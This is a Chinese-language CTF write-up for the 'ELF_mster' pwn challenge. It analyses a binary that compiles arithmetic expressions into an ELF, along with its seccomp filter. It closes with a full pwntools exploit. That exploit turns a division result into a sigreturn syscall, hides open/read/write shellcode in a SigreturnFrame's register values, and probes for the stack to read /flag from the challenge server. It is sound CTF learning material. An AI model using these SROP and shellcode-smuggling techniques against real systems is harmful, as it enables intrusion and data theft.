---
title: "ELF_mster｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week3，ELF_mster 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week3"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 16
challenge: "ELF_mster"
discipline: "Pwn"
week: "Week3"
ShowToc: true
ShowPostNavLinks: true
---

ez，baby，mster三者一个也不能碰，这题更是给我写破防了

这题往SROP方向走，但同时存在shellcode，异于我之前写的栈溢出控制rip然后开始的操作，这题会把我的输入当作源代码，把我的表达式翻译成一个ELF然后执行它，所以这题想教我的思维是：我应该如何利用这八个词的语言造出上面机器码来让我得到flag。

我写pwn题的时候很少用到动调，差不多就是先读伪代码看看有没有漏洞，再看看汇编有没有漏洞，寻思如何利用漏洞，这样做有个缺点就是解题时间很长，而且难题大概率是做不出来，比如week4的一些题

思维路径大概就是：

先看保护再看沙箱：

```python
File:     /mnt/hgfs/VM_Share/2026 geek ELF_master/pwn
Arch:     amd64
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No

```

```python
echo@echo-VMware-Virtual-Platform:/mnt/hgfs/VM_Share/2026 geek ELF_master$ seccomp-tools dump ./pwn
1;
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x0c 0xc000003e  if (A != ARCH_X86_64) goto 0014
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x15 0x09 0x00 0x00000002  if (A == open) goto 0013
 0004: 0x15 0x08 0x00 0x00000000  if (A == read) goto 0013
 0005: 0x15 0x07 0x00 0x00000001  if (A == write) goto 0013
 0006: 0x15 0x06 0x00 0x0000003c  if (A == exit) goto 0013
 0007: 0x15 0x05 0x00 0x0000000f  if (A == rt_sigreturn) goto 0013
 0008: 0x15 0x00 0x05 0x0000003b  if (A != execve) goto 0014
 0009: 0x20 0x00 0x00 0x00000014  A = filename >> 32 # execve(filename, argv, envp)
 0010: 0x15 0x00 0x03 0x00005f2e  if (A != 0x5f2e) goto 0014
 0011: 0x20 0x00 0x00 0x00000010  A = filename # execve(filename, argv, envp)
 0012: 0x15 0x00 0x01 0xde67d013  if (A != 0xde67d013) goto 0014
 0013: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0014: 0x06 0x00 0x00 0x00000000  return KILL

```

我先当作一个正常的pwn题写的，觉得也是栈溢出或是什么，但是当我看到read(0, &master_in, 0x1000u)代码的时候我就否定这个思路了，因为master_in是在.bss段的，而不是在栈的，或者说欸我不死心，我觉得能栈迁移！栈迁移个蛋我连旧rbp都碰不到，而且这个也溢出不了master_in段，因为读入的字节和其大小完全吻合，所以这题要放弃栈相关的路径依赖，我输入的字节被放入了.bss中的那个master_in，然后其被yylex函数逐字符取出，因为我写代码块方便加注释，写代码块吧

```python
__int64 yylex()
{
  const unsigned __int16 *v0;   // ctype 位表基址（__ctype_b_loc() 的返回值）
  char v2;                      // 当前字符，每次只装 1 个
  __int64 yylval;               // 数字 token 的值

  do                                   // ① 跳过所有空白
  {
    v0 = *__ctype_b_loc();
    v2 = master_get();                 // 每轮取 1 个字符
  }
  while ( (v0[v2] & 0x2000) != 0 );    // 0x2000 = _ISspace

  if ( ((*__ctype_b_loc())[v2] & 0x800) == 0 )   // ② 不是数字
    return (unsigned int)v2;                     //    单字符运算符，ASCII 码直接当 token 号

  yylval = 0;                                    // ③ 是数字：边读边累加
  while ( ((*__ctype_b_loc())[v2] & 0x800) != 0 ) //   0x800 = _ISdigit
  {
    yylval = 10 * yylval + v2 - 48;               //   48='0'，十进制进位
    v2 = master_get();                            //   再取下一个字符
  }
  master_unget((unsigned int)v2);                 // ④ 退出时 v2 是多读的非数字字符，退回
  ::yylval = yylval;                              //    数字值经全局 yylval 交给语法分析器
  return 258;                                     //    0x102 = NUMBER token
}
```

里面用到了master_get，我把这个伪代码加注释也表示出来：

```python
__int64 master_get()
{
  unsigned __int8 *master_cur;
  unsigned __int8 master_peek;

  if ( ::master_peek == -2 )              // 回退槽为空：-2 就是 0xFE，见下面的说明
  {
    // ---- 真读分支：数据区是 master_in[0..4095]，cur最多走到 4095 ----
    if ( ::master_cur - &master_in > 4095 )   // 指针相减 = 已消费字节数
      yyerror("input too long");              // 再往下读就越界，直接报错退出

    master_cur = (unsigned __int8 *)::master_cur;             // 局部 = 全局cur（当前待读位置）
    ::master_cur = (_UNKNOWN *)((char *)::master_cur + 1);    // 全局cur先 +1
    return *master_cur;                  // 返回的是“移动前”那个位置 → 语义就是 *cur++
  }
  else
  {
    // ---- 回退分支：上一轮多读了 1 个字符，先吐它（只能回退一层） ----
    master_peek = ::master_peek;          // 局部 = 回退槽里的字符
    ::master_peek = -2;                   // 用完清空，下次再进来走真读
    return master_peek;                   // 把这个字符还给调用者
  }
}
```

要写这题，我当时写的时候这会肯定无思路，我能做的只有追踪我输入的数据被如何处理了,目前我知道的处理都有：

```python
stdin --read(0x1000)--> master_in[4096] (.bss @0x51e0)
                              ↑
                     master_cur 游标（初值 0x51e0），每次 *cur++
                              ↑
                     master_get() 一次一字节
                              ↑
                     yylex() 循环里反复调，拼出数字 / 返回运算符
```

然后我去看了lower_insn那个函数，因为这是我输入的一部分，我当时的思路只有追踪目前的输入，函数太长了我直接说我发现了什么：只有 6 个 case（imm + 五种运算）每个 case 就是往 textseg 里 emit_bytes 一段写死的字节，也就是说能生成的机器码集合是封闭而有限的，一条open都没有，我当时崩溃在这里了，什么叫我分析半天连open都没有，于是我就开始满处翻找，这个时候肯定有小巧思，出题人不会给我无解的题，看 emit_elf_tail（0x179d）时看到它无条件 emit_bytes(elfend, 2)，而 elfend@0x513d 是 0f 05= syscall，前面 0x5138 是 b8 3c 00 00 00=mov eax,60，尽管补WP的时候我已经写完了但是我再写一次这个还是会心跳加快，这太妙了，只要我能让 rax 在执行 syscall 前不等于 60，这条指令就变成了任意 syscall，也就是说这给我了继续思考的方向:

我需要找一个能改rax的东西，这个东西出现在之前读到的6个模板，op_div，op_mul，op_rem这三个里面有mov rax,rdi，而div和rem里面还有xor edx,edx，所以我有一次完全可控的syscall，我已发现一次免费机会！那我肯定要用SROP，不然我都对不起我二面花的那一周，所以我写30/2让它算出来15然后rax就被设置成这个了，syscall就出来SROP了

接下来我就要思考，我要用SROP，我肯定要写frame，我frame放哪？sigreturn 的行为是"从 rsp 指向的内存恢复上下文"，但 a.out 里的 rsp 是它自己的栈，我不知道在哪、也没法提前往里写，那我能怎么办，开gdb动调一波吗，我能做的无非只有看一遍函数，恰好看到了yyparse的求值方式，发现整个表达式求值就是靠栈传递中间结果（add 是 pop rsi; pop rdi; ... push rdi，栈式求值），所以每个数字都push，这代表栈上天然排着一串我完全可控的qword且顺序由输入顺序决定而sigreturn恰恰就是从 rsp 往上读一串 qword 当寄存器，我要写的frame就是程序在栈上帮我排的东西而frame 里的寄存器值，在 textseg 里是movabs rdi, imm的立即数字段，那8个字节在代码段里，sigreturn 把rip设过去，CPU 就把它当指令执行，这下就爽了欸嘿嘿，但是我用ORW有可写内存，这题我只能写栈上，因为我没看到有什么地方给我可写权限了，我也泄露不了栈地址，但我可以用write(1，addr，1)试探，我称其为试探法，如果其映射了就不会给我报错误，而是写入一字节后返回1，那我就从0x7ff000000000一层层扫直到扫出来栈不就行了。而这题的ORW我直接写在ucontext段的其他没必要的寄存器里面了，这样又可以当SROP的一部分又可以完成自己的使命，不然我真不知道要把shellcode写哪里了

exp:

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'error'

# 每段 ≤6 字节代码 + eb + 跳转偏移 = 8 字节, 藏进 sigreturn frame 的寄存器值
# 这些值既被压栈(frame)又作为 textseg 里可执行的立即数
pl = []
pl.append(u64(asm('mov eax, edx; mov edi, edx; syscall').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                     # 0: write(1, rsi, 1)
pl.append(u64(asm('test rax, rax; jns $+30').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                                # 1: rax>=0 命中, 否则下一段
pl.append(u64(asm('add rsi, r9; jmp $-25').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                                  # 2: rsi += 0x10000 回段0
pl.append(u64(asm('mov rsp, rsi; push 0').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                                   # 3: rsp = 扫到的栈
pl.append(u64(asm('push r8; push 2; pop rax').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x0e'))                               # 4: 压 "/flag", rax=2 (跳过 rsi 段)
pl.append(u64(asm('mov rdi, rsp; xor rsi, rsi').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                             # 5: rdi = "/flag"
pl.append(u64(asm('push rsi; pop rdx; push rsp; pop rdi; syscall').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))          # 6: open("/flag", 0, 0)
pl.append(u64(asm('push rax; pop rdi; push r11; pop rdx').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                   # 7: fd, 巨大 count
pl.append(u64(asm('xor eax, eax; push rsp; pop rsi; syscall').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))               # 8: read(fd, rsp, count)
pl.append(u64(asm('push 1; pop rax; push 1').rstrip(b'\x90').ljust(6, b'\x90') + b'\xeb\x03'))                                # 9: rax=1(write)
pl.append(u64(asm('pop rdi; syscall').rstrip(b'\x90').ljust(6, b'\x90') + b'\x90\x90'))                                       # 10: write(1, buf, count)

f = SigreturnFrame()
f.rip = 0x313370ed        # 第一条 shellcode 段(pl[0])在 textseg 的地址
f.r8 = u64(b'/flag\x00\x00\x00')
f.r9 = 0x10000            # 扫描步长
f.r10 = 0x69420           # 生成时替换成 15/1 造 rax=15
f.r11 = pl[10]
f.r12 = pl[9]
f.r13 = pl[8]
f.r14 = pl[7]
f.r15 = pl[6]
f.rdi = pl[5]
f.rsi = 0x7ff000000000    # 栈扫描起点
f.rbp = pl[4]
f.rbx = pl[3]
f.rdx = 1
f.rax = pl[2]
f.rcx = pl[1]
f.rsp = pl[0]

inp = b''
for v in reversed(f.values()):
    if v == 0x69420:
        inp += b'15/1;'
    else:
        inp += f'{v};'.encode()

io = remote('nc1.ctfplus.cn', 36809)
io.send(inp)
io.shutdown('send')
print(io.recvrepeat(15)[:200].decode(errors='replace'))
```
